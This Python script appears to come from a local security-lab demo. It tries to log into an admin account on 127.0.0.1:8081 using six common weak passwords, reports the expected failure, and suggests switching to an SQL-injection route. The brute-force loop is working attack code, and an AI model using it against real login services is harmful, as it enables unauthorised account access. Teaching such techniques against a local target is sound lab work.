"""备选路线 B：尝试用常见弱口令字典爆破 admin 账户（真实请求，非模拟）。
仅访问本地靶机 127.0.0.1:8081，靶机的启停由插件在选中场景时统一负责，
这里是纯粹的攻击逻辑，不掺杂拉起靶机这类环境准备工作。由于本靶机的 admin
密码是启动时随机生成的 16 位十六进制字符串，这条路线在现实中大概率会失败——
这里如实展示失败结果，用于演示"攻击树"里一条走不通的分支，需要人工判断后
改走 SQL 注入这条路线。
"""
import http.client
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "targets"))
import common  # noqa: E402

HOST = common.HOST
PORT = 8081

COMMON_PASSWORDS = ["admin", "password", "123456", "admin123", "root", "letmein"]


def try_login(conn: http.client.HTTPConnection, username: str, password: str) -> bool:
    payload = {"username": username, "password": password}
    body = urllib.parse.urlencode(payload)
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    conn.request("POST", "/login", body=body, headers=headers)
    resp = conn.getresponse()
    resp.read()
    return resp.status == 302


def main():
    conn = http.client.HTTPConnection(HOST, PORT, timeout=3)

    print(f"[*] 对 admin 账户尝试 {len(COMMON_PASSWORDS)} 个常见弱口令 ...")
    for pw in COMMON_PASSWORDS:
        ok = try_login(conn, "admin", pw)
        print(f"    admin:{pw:<10} -> {'成功' if ok else '失败(401)'}")
        if ok:
            print(f"[+] 弱口令命中: {pw}")
            conn.close()
            return

    conn.close()
    print("[-] 字典耗尽，弱口令爆破未命中（admin 密码为随机生成，这条路线走不通）")
    print("[!] 建议：切换到 SQL 注入路线 (step_1a_sqli_bypass)")


if __name__ == "__main__":
    main()
